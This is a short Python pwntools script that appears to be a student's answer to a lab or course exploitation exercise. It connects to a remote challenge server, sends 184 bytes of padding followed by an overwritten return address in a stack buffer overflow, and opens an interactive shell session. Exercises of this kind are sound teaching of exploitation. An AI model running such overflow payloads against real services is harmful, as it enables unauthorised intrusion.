from pwn import *
from pwn import p64, p32

# Variables
nim = '13522142;6da27b78'
soal = '5'

# Connect
p = remote('sister21.tech', 32776)
p.sendline(nim)
p.sendline(soal)

# Exploit
buffer_size =  184 

payload = b'A' * buffer_size + p64(0x0000000000400c60)
# payload += gadget_one_addr + gadget_two_addr
# payload += win_addr
# payload += target_value_1 + target_value_2

p.sendline(payload)
p.interactive()
